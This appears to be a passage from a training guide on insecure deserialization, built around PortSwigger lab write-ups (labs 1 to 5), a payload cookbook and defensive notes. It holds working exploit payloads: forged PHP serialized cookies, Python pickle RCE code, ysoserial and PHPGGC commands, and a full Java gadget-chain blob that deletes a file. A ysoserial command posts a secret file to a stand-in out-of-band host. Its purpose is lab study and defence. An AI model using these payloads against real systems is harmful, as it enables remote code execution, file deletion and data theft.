  - In the exam, use source code review and out-of-band exfiltration rather than deleting the lab file.

### Payload Cookbook

#### PHP - tamper properties

```text
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}
```

#### PHP - type juggling

```text
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}
```

#### PHP - arbitrary object injection

```text
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

#### Java - ysoserial

```bash
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

#### Java - out-of-band file exfiltration

```bash
java -jar ysoserial-all.jar CommonsCollections3 'wget http://OASTIFY.COM --post-file=/home/carlos/secret' | base64 -w 0
```

#### PHPGGC - Symfony RCE

```bash
php phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64 -w 0
```

#### Python pickle RCE

```python
import pickle, base64, os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

print(base64.b64encode(pickle.dumps(RCE())).decode())
```

#### Python JSONPickle RCE

```python
import jsonpickle, os

class RCE:
    def __reduce__(self):
        return os.system, ("id",)

print(jsonpickle.encode(RCE()))
```

#### PHP PHAR payload

```bash
phpggc -p phar Symfony/RCE4 exec 'id' -o exploit.phar
```

### Quick Exam Checklist

- [ ] Logged in and inspected every cookie and hidden field?
- [ ] Decoded Base64/URL encoding and identified the serialization format?
- [ ] Tried simple property tampering before gadget chains?
- [ ] Checked for loose comparison/type juggling opportunities?
- [ ] Checked application functionality that uses serialized values (avatar path, file paths, roles)?
- [ ] Checked source disclosure (`~`, `.bak`) and magic methods?
- [ ] Identified framework/language versions and available gadget chains?
- [ ] Checked signed cookies for leaked secrets or debug endpoints?
- [ ] Generated the payload with the correct chain/version?
- [ ] URL-encoded/Base64-encoded exactly as expected by the target?
- [ ] If signed, signed the exact token bytes with the correct HMAC algorithm?
- [ ] Verified success through the app response, file effect, OOB callback, or traceback?
- [ ] Did not treat a 500 error as failure without checking whether the command ran?

## Defensive Notes

- Avoid deserializing user-controlled data; use simple data formats such as JSON when possible.
- If native serialization cannot be avoided, protect it with a strong HMAC/signature and keep the signing key secret. Do not expose debug pages such as `phpinfo()`.
- In PHP, use `unserialize($data, ["allowed_classes" => false])` or a strict class allowlist where possible.
- Upgrade PHP to 8.0+ to disable automatic PHAR metadata deserialization by default, and validate file uploads and paths.
- Use safe YAML loaders (`yaml.safe_load`) instead of `yaml.load()` on untrusted input.
- Keep frameworks and libraries patched; many gadgets rely on old library versions.
- Run applications with least privilege so a deserialization bug cannot easily read `/home/carlos/secret` or delete arbitrary files.

## PortSwigger Labs - Write-Ups

### Lab 1: Modifying serialized objects

**Goal:** To solve the lab, edit the serialized object in the session cookie to exploit this vulnerability and gain administrative privileges. Then delete the user `carlos`.

**Analysis:**

When we analyze the lab, we can see a serialized object in the user cookie after login.

```cookie
Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjowO30%3d
```

```decode
O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:0;}
```

**Exploitation:**

We change the admin value `"admin";b:0;` to `"admin";b:1` in Repeater > Inspector.

Then we send the request and see:

```request
GET /my-account?id=wiener HTTP/2
Host: 0adc006803ec840480bf671600440000.web-security-academy.net
Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30%3d
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0adc006803ec840480bf671600440000.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

But in the response we don't see any admin-related content, so we change the path to:

```request
GET /admin?id=wiener HTTP/2
Host: 0adc006803ec840480bf671600440000.web-security-academy.net
Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czo1OiJhZG1pbiI7YjoxO30%3d
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0adc006803ec840480bf671600440000.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```response 

 <span>wiener - </span>
<a href="/admin/delete?username=wiener">Delete</a>
</div>
<div>
<span>carlos - </span>
<a href="/admin/delete?username=carlos">Delete</a>
```

We can see the delete URL for `carlos`. We can use `GET /admin/delete?username=carlos` to send the request, and the lab is solved.

### Lab 2: Modifying serialized data types

**Goal:** To solve the lab, edit the serialized object in the session cookie to access the administrator account. Then delete the user `carlos`.

**Analysis:**

It is the same as before: when we log in, we can see a Base64-encoded cookie that contains a serialized object.

```base64
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJmZm1meGdib3A2bWV6YWZjNnFjaG15Z2ptdnhpMzRudSI7fQ%3d%3d
```

```decode
O:4:"User":2:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"ffmfxgbop6mezafc6qchmygjmvxi34nu";}
```

The lab's server probably does something like this after deserializing:

```php
$user = unserialize($_COOKIE['session']);
if ($user->username == 'administrator' && $user->access_token == $expected_admin_token) {
    // grant admin panel access
}
```
Notice that it uses `==` (loose comparison), not `===` (strict comparison).

In PHP, loose comparison performs type juggling. When you compare an integer to a string, PHP converts the string to a number:

- `0 == "ffmfxgbop6mezafc6qchmygjmvxi34nu"` -> In the lab's PHP version/context, this can evaluate to true because the string does not begin with a nonzero numeric value, so it is treated as `0`.

So, by sending:

- `username = "administrator"` (passes the first check)
- `access_token = 0` (integer, compared loosely against the real admin token string; passes due to type juggling)

we bypass authentication without knowing the real admin access token.

```decode
O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}
```

```encode
Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjEzOiJhZG1pbmlzdHJhdG9yIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO2k6MDt9
```

**Exploitation:**

```request
GET /admin?id=wiener HTTP/2
Host: 0a5200f103c6b23e8269bfa300bb008f.web-security-academy.net
Cookie: session=Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjEzOiJhZG1pbmlzdHJhdG9yIjtzOjEyOiJhY2Nlc3NfdG9rZW4iO2k6MDt9
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```Response
 <a href="/admin/delete?username=wiener">Delete</a>
 </div>
 <div>
 <span>carlos - </span>
  <a href="/admin/delete?username=carlos">Delete</a>
```

Change the request path to `GET /admin/delete?username=carlos`, which we can use because we bypassed the admin check, and the lab is solved.

### Lab 3: Using application functionality to exploit insecure deserialization

**Goal:** To solve the lab, edit the serialized object in the session cookie and use it to delete the `morale.txt` file from Carlos's home directory.

**Analysis:**

We can see the cookie value is serialized into:

```decode 
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"gqsno6y0991srmdswuv90jqltje78vev";s:11:"avatar_link";s:19:"users/wiener/avatar";}
```
This is strangely connected to the user avatar link.

There is also a "delete account" option that sends a POST request to `/my-account/delete`.

```request 
POST /my-account/delete HTTP/2
Host: 0a9a00da03ccb4ee8279021f00370021.web-security-academy.net
Cookie: session=Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJncXNubzZ5MDk5MXNybWRzd3V2OTBqcWx0amU3OHZldiI7czoxMToiYXZhdGFyX2xpbmsiO3M6MTk6InVzZXJzL3dpZW5lci9hdmF0YXIiO30%3d
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0a9a00da03ccb4ee8279021f00370021.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

**Exploitation:**

We modify the serialized cookie value to:

```decode 
O:4:"User":3:{s:8:"username";s:6:"wiener";s:12:"access_token";s:32:"gqsno6y0991srmdswuv90jqltje78vev";s:11:"avatar_link";s:23:"/home/carlos/morale.txt";}
```

```encode 
Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJncXNubzZ5MDk5MXNybWRzd3V2OTBqcWx0amU3OHZldiI7czoxMToiYXZhdGFyX2xpbmsiO3M6MjM6Ii9ob21lL2Nhcmxvcy9tb3JhbGUudHh0Ijt9
```

```request 
POST /my-account/delete HTTP/2
Host: 0a9a00da03ccb4ee8279021f00370021.web-security-academy.net
Cookie: session=Tzo0OiJVc2VyIjozOntzOjg6InVzZXJuYW1lIjtzOjY6IndpZW5lciI7czoxMjoiYWNjZXNzX3Rva2VuIjtzOjMyOiJncXNubzZ5MDk5MXNybWRzd3V2OTBqcWx0amU3OHZldiI7czoxMToiYXZhdGFyX2xpbmsiO3M6MjM6Ii9ob21lL2Nhcmxvcy9tb3JhbGUudHh0Ijt9
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0a9a00da03ccb4ee8279021f00370021.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```

When we send the request, we can see the lab is solved.

### Lab 4: Arbitrary object injection in PHP

**Goal:** To solve the lab, create and inject a malicious serialized object to delete the `morale.txt` file from Carlos's home directory.

**Analysis:**

We can see that the cookie is serialized, but nothing looks strange at first. When we analyze every request in the sitemap, we find a source file request that looks interesting:

`/libs/CustomTemplate.php`

So we try to view that file by appending a tilde (`~`):

```request
GET /libs/CustomTemplate.php~ HTTP/2
Host: 0a1700d3035f881e815e264200f4004e.web-security-academy.net
Cache-Control: max-age=0
Sec-Ch-Ua: "Google Chrome";v="159", "Not=A?Brand";v="8", "Chromium";v="159"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Accept-Language: en-US;q=0.9,en;q=0.8
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: none
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Accept-Encoding: gzip, deflate, br
```

```php
<?php

class CustomTemplate {
    private $template_file_path;
    private $lock_file_path;

    public function __construct($template_file_path) {
        $this->template_file_path = $template_file_path;
        $this->lock_file_path = $template_file_path . ".lock";
    }

    private function isTemplateLocked() {
        return file_exists($this->lock_file_path);
    }

    public function getTemplate() {
        return file_get_contents($this->template_file_path);
    }

    public function saveTemplate($template) {
        if (!isTemplateLocked()) {
            if (file_put_contents($this->lock_file_path, "") === false) {
                throw new Exception("Could not write to " . $this->lock_file_path);
            }
            if (file_put_contents($this->template_file_path, $template) === false) {
                throw new Exception("Could not write to " . $this->template_file_path);
            }
        }
    }

    function __destruct() {
        // Carlos thought this would be a good idea
        if (file_exists($this->lock_file_path)) {
            unlink($this->lock_file_path);
        }
    }
}

?>
```

Then we find the PHP source code, which we can read.

The vulnerable part is the `__destruct()` method. It runs automatically when the object is destroyed at the end of the request. It checks whether `$this->lock_file_path` exists and, if so, calls `unlink()` on that path. Since we control `lock_file_path` after deserialization, we can set it to `/home/carlos/morale.txt`. The file exists, so `unlink()` deletes it. We do not need to set `template_file_path` because the destructor only uses `lock_file_path`.

**Exploitation:**

```decode
O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}
```

We build the serialized payload like this, encode it, and place it in the cookie:

```encode 
TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==
```

```request
GET /my-account?id=wiener HTTP/2
Host: 0a1700d3035f881e815e264200f4004e.web-security-academy.net
Cookie: session=TzoxNDoiQ3VzdG9tVGVtcGxhdGUiOjE6e3M6MTQ6ImxvY2tfZmlsZV9wYXRoIjtzOjIzOiIvaG9tZS9jYXJsb3MvbW9yYWxlLnR4dCI7fQ==
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0a1700d3035f881e815e264200f4004e.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

Then we send the request, get a `500` response, and the lab is solved.

### Lab 5: Exploiting Java deserialization with Apache Commons

**Goal:** To solve the lab, use a third-party tool to generate a malicious serialized object containing a remote code execution payload. Then pass this object into the website to delete the `morale.txt` file from Carlos's home directory.

**Analysis:**

After logging in as `wiener:peter`, we can see the session cookie is a Base64-encoded value that starts with `rO0`.

```cookie
Cookie: session=rO0ABXNyAC9sYWIuYWN0aW9ucy5jb21tb24uc2VyaWFsaXphYmxlLkFjY2Vzc1Rva2VuVXNlchlR/OUSJ6mBAgACTAALYWNjZXNzVG9rZW50ABJMamF2YS9sYW5nL1N0cmluZztMAAh1c2VybmFtZXEAfgABeHB0ACBpajl4bnNvMWdva2J3bDVjMnQ5MmN1b2Z0aml0a21kNHQABndpZW5lcg%3d%3d
```

`rO0` is a strong indicator of a Java serialized object because it is the Base64 encoding of the Java serialization magic bytes `AC ED 00 05`. If we URL-decode and Base64-decode the cookie, we get a serialized `AccessTokenUser` object containing our username and access token (some non-printable bytes, but the class name and username are visible).

This tells us:

- The backend is Java.
- The session cookie is passed to `ObjectInputStream.readObject()`.
- Apache Commons Collections is loaded on the classpath (the lab description tells us this).

Java deserialization is dangerous because `readObject()` does not just restore data; it reconstructs live objects and can trigger methods inside them. Apache Commons Collections contains classes whose methods can be chained together so that `readObject()` eventually reaches `Runtime.exec()`. This is called a gadget chain. The tool `ysoserial` ships these chains prebuilt, and `CommonsCollections4` matches `commons-collections4` 4.x.

**Exploitation:**

1. Download `ysoserial` (`ysoserial-all.jar`) from the official repository.

2. Build the payload. Since Java 16+ blocks access to internal packages by default, we need the `--add-opens` flags. On Java 15 and below, the flags are not needed.

```bash
# Java 16 and above
java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED \
     --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED \
     --add-opens=java.base/java.net=ALL-UNNAMED \
     --add-opens=java.base/java.util=ALL-UNNAMED \
     -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0

# Java 15 and below
java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64 -w 0
```

`CommonsCollections4` is the gadget chain name, and `rm /home/carlos/morale.txt` is the OS command that will be executed on the server. `base64 -w 0` converts the binary serialized object into one line of text safe for a cookie.

3. The output is a long Base64 string. Because Base64 contains `+`, `/`, and `=`, which can break cookie parsing, URL-encode the value in Burp (`Ctrl+U`) after pasting it. Our generated payload (Base64) looked like:

```base64
rO0ABXNyABdqYXZhLnV0aWwuUHJpb3JpdHlRdWV1ZZTaMLT7P4KxAwACSQAEc2l6ZUwACmNvbXBhcmF0b3J0ABZMamF2YS91dGlsL0NvbXBhcmF0b3I7eHAAAAACc3IAQm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9uczQuY29tcGFyYXRvcnMuVHJhbnNmb3JtaW5nQ29tcGFyYXRvci/5hPArsQjMAgACTAAJZGVjb3JhdGVkcQB+AAFMAAt0cmFuc2Zvcm1lcnQALUxvcmcvYXBhY2hlL2NvbW1vbnMvY29sbGVjdGlvbnM0L1RyYW5zZm9ybWVyO3hwc3IAQG9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9uczQuY29tcGFyYXRvcnMuQ29tcGFyYWJsZUNvbXBhcmF0b3L79JkluG6xNwIAAHhwc3IAO29yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9uczQuZnVuY3RvcnMuQ2hhaW5lZFRyYW5zZm9ybWVyMMeX7Ch6lwQCAAFbAA1pVHJhbnNmb3JtZXJzdAAuW0xvcmcvYXBhY2hlL2NvbW1vbnMvY29sbGVjdGlvbnM0L1RyYW5zZm9ybWVyO3hwdXIALltMb3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zNC5UcmFuc2Zvcm1lcjs5gTr7CNo/pQIAAHhwAAAAAnNyADxvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnM0LmZ1bmN0b3JzLkNvbnN0YW50VHJhbnNmb3JtZXJYdpARQQKxlAIAAUwACWlDb25zdGFudHQAEkxqYXZhL2xhbmcvT2JqZWN0O3hwdnIAN2NvbS5zdW4ub3JnLmFwYWNoZS54YWxhbi5pbnRlcm5hbC54c2x0Yy50cmF4LlRyQVhGaWx0ZXIAAAAAAAAAAAAAAHhwc3IAP29yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9uczQuZnVuY3RvcnMuSW5zdGFudGlhdGVUcmFuc2Zvcm1lcjSL9H+khtA7AgACWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7WwALaVBhcmFtVHlwZXN0ABJbTGphdmEvbGFuZy9DbGFzczt4cHVyABNbTGphdmEubGFuZy5PYmplY3Q7kM5YnxBzKWwCAAB4cAAAAAFzcgA6Y29tLnN1bi5vcmcuYXBhY2hlLnhhbGFuLmludGVybmFsLnhzbHRjLnRyYXguVGVtcGxhdGVzSW1wbAlXT8FurKszAwAGSQANX2luZGVudE51bWJlckkADl90cmFuc2xldEluZGV4WwAKX2J5dGVjb2Rlc3QAA1tbQlsABl9jbGFzc3EAfgAUTAAFX25hbWV0ABJMamF2YS9sYW5nL1N0cmluZztMABFfb3V0cHV0UHJvcGVydGllc3QAFkxqYXZhL3V0aWwvUHJvcGVydGllczt4cAAAAAD/////dXIAA1tbQkv9GRVnZ9s3AgAAeHAAAAACdXIAAltCrPMX+AYIVOACAAB4cAAABq7K/rq+AAAAMgA5CgADACIHADcHACUHACYBABBzZXJpYWxWZXJzaW9uVUlEAQABSgEADUNvbnN0YW50VmFsdWUFrSCT85Hd7z4BAAY8aW5pdD4BAAMoKVYBAARDb2RlAQAPTGluZU51bWJlclRhYmxlAQASTG9jYWxWYXJpYWJsZVRhYmxlAQAEdGhpcwEAE1N0dWJUcmFuc2xldFBheWxvYWQBAAxJbm5lckNsYXNzZXMBADVMeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRTdHViVHJhbnNsZXRQYXlsb2FkOwEACXRyYW5zZm9ybQEAcihMY29tL3N1bi9vcmcvYXBhY2hlL3hhbGFuL2ludGVybmFsL3hzbHRjL0RPTTtbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEACGRvY3VtZW50AQAtTGNvbS9zdW4vb3JnL2FwYWNoZS94YWxhbi9pbnRlcm5hbC94c2x0Yy9ET007AQAIaGFuZGxlcnMBAEJbTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApFeGNlcHRpb25zBwAnAQCmKExjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvRE9NO0xjb20vc3VuL29yZy9hcGFjaGUveG1sL2ludGVybmFsL2R0bS9EVE1BeGlzSXRlcmF0b3I7TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjspVgEACGl0ZXJhdG9yAQA1TGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvZHRtL0RUTUF4aXNJdGVyYXRvcjsBAAdoYW5kbGVyAQBBTGNvbS9zdW4vb3JnL2FwYWNoZS94bWwvaW50ZXJuYWwvc2VyaWFsaXplci9TZXJpYWxpemF0aW9uSGFuZGxlcjsBAApTb3VyY2VGaWxlAQAMR2FkZ2V0cy5qYXZhDAAKAAsHACgBADN5c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzJFN0dWJUcmFuc2xldFBheWxvYWQBAEBjb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvcnVudGltZS9BYnN0cmFjdFRyYW5zbGV0AQAUamF2YS9pby9TZXJpYWxpemFibGUBADljb20vc3VuL29yZy9hcGFjaGUveGFsYW4vaW50ZXJuYWwveHNsdGMvVHJhbnNsZXRFeGNlcHRpb24BAB95c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzAQAIPGNsaW5pdD4BABFqYXZhL2xhbmcvUnVudGltZQcAKgEACmdldFJ1bnRpbWUBABUoKUxqYXZhL2xhbmcvUnVudGltZTsMACwALQoAKwAuAQAacm0gL2hvbWUvY2FybG9zL21vcmFsZS50eHQIADABAARleGVjAQAnKExqYXZhL2xhbmcvU3RyaW5nOylMamF2YS9sYW5nL1Byb2Nlc3M7DAAyADMKACsANAEADVN0YWNrTWFwVGFibGUBAB15c29zZXJpYWwvUHduZXIxNDQzNTAyNTM5MDU4OAEAH0x5c29zZXJpYWwvUHduZXIxNDQzNTAyNTM5MDU4ODsAIQACAAMAAQAEAAEAGgAFAAYAAQAHAAAAAgAIAAQAAQAKAAsAAQAMAAAALwABAAEAAAAFKrcAAbEAAAACAA0AAAAGAAEAAAAvAA4AAAAMAAEAAAAFAA8AOAAAAAEAEwAUAAIADAAAAD8AAAADAAAAAbEAAAACAA0AAAAGAAEAAAA0AA4AAAAgAAMAAAABAA8AOAAAAAAAAQAVABYAAQAAAAEAFwAYAAIAGQAAAAQAAQAaAAEAEwAbAAIADAAAAEkAAAAEAAAAAbEAAAACAA0AAAAGAAEAAAA4AA4AAAAqAAQAAAABAA8AOAAAAAAAAQAVABYAAQAAAAEAHAAdAAIAAAABAB4AHwADABkAAAAEAAEAGgAIACkACwABAAwAAAAkAAMAAgAAAA+nAAMBTLgALxIxtgA1V7EAAAABADYAAAADAAEDAAIAIAAAAAIAIQARAAAACgABAAIAIwAQAAl1cQB+AB8AAAHUyv66vgAAADIAGwoAAwAVBwAXBwAYBwAZAQAQc2VyaWFsVmVyc2lvblVJRAEAAUoBAA1Db25zdGFudFZhbHVlBXHmae48bUcYAQAGPGluaXQ+AQADKClWAQAEQ29kZQEAD0xpbmVOdW1iZXJUYWJsZQEAEkxvY2FsVmFyaWFibGVUYWJsZQEABHRoaXMBAANGb28BAAxJbm5lckNsYXNzZXMBACVMeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRGb287AQAKU291cmNlRmlsZQEADEdhZGdldHMuamF2YQwACgALBwAaAQAjeXNvc2VyaWFsL3BheWxvYWRzL3V0aWwvR2FkZ2V0cyRGb28BABBqYXZhL2xhbmcvT2JqZWN0AQAUamF2YS9pby9TZXJpYWxpemFibGUBAB95c29zZXJpYWwvcGF5bG9hZHMvdXRpbC9HYWRnZXRzACEAAgADAAEABAABABoABQAGAAEABwAAAAIACAABAAEACgALAAEADAAAAC8AAQABAAAABSq3AAGxAAAAAgANAAAABgABAAAAPAAOAAAADAABAAAABQAPABIAAAACABMAAAACABQAEQAAAAoAAQACABYAEAAJcHQABFB3bnJwdwEAeHVyABJbTGphdmEubGFuZy5DbGFzczurFteuy81amQIAAHhwAAAAAXZyAB1qYXZheC54bWwudHJhbnNmb3JtLlRlbXBsYXRlcwAAAAAAAAAAAAAAeHB3BAAAAANzcgARamF2YS5sYW5nLkludGVnZXIS4qCk94GHOAIAAUkABXZhbHVleHIAEGphdmEubGFuZy5OdW1iZXKGrJUdC5TgiwIAAHhwAAAAAXEAfgApeA==
```

4. Send a request containing the session cookie to Burp Repeater. Replace the `session` value with the generated payload.

```request
GET /my-account?id=wiener HTTP/2
Host: 0a26003b0497764080a1d51d00f70092.web-security-academy.net
Cookie: session=<URL-encoded Base64 of the gadget-chain object>
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: navigate
Sec-Fetch-User: ?1
Sec-Fetch-Dest: document
Sec-Ch-Ua: "Chromium";v="159", "Not/A)Brand";v="8"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Linux"
Referer: https://0a26003b0497764080a1d51d00f70092.web-security-academy.net/login
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Priority: u=0, i
```

```response
HTTP/2 500 Internal Server Error
```

The server deserializes the cookie, the Commons Collections gadget chain fires, `Runtime.exec("rm /home/carlos/morale.txt")` runs, and the file is deleted. The 500 error is expected because the injected object is not the `AccessTokenUser` the application expects, but the command has already executed during `readObject()`. The lab is then marked as solved.

Gadget chain concept (simplified):

```
ObjectInputStream.readObject()
  -> PriorityQueue.readObject()
  -> TransformingComparator.compare()
  -> ChainedTransformer.transform()
  -> ConstantTransformer / InvokerTransformer
  -> Runtime.getRuntime().exec("rm /home/carlos/morale.txt")
```

Note: if `CommonsCollections4` does not work, try other Commons chains such as `CommonsCollections2` (commons-collections4) or `CommonsCollections1/3/5/6/7` (commons-collections 3.x).

### Lab 6: Exploiting PHP deserialization with a pre-built gadget chain

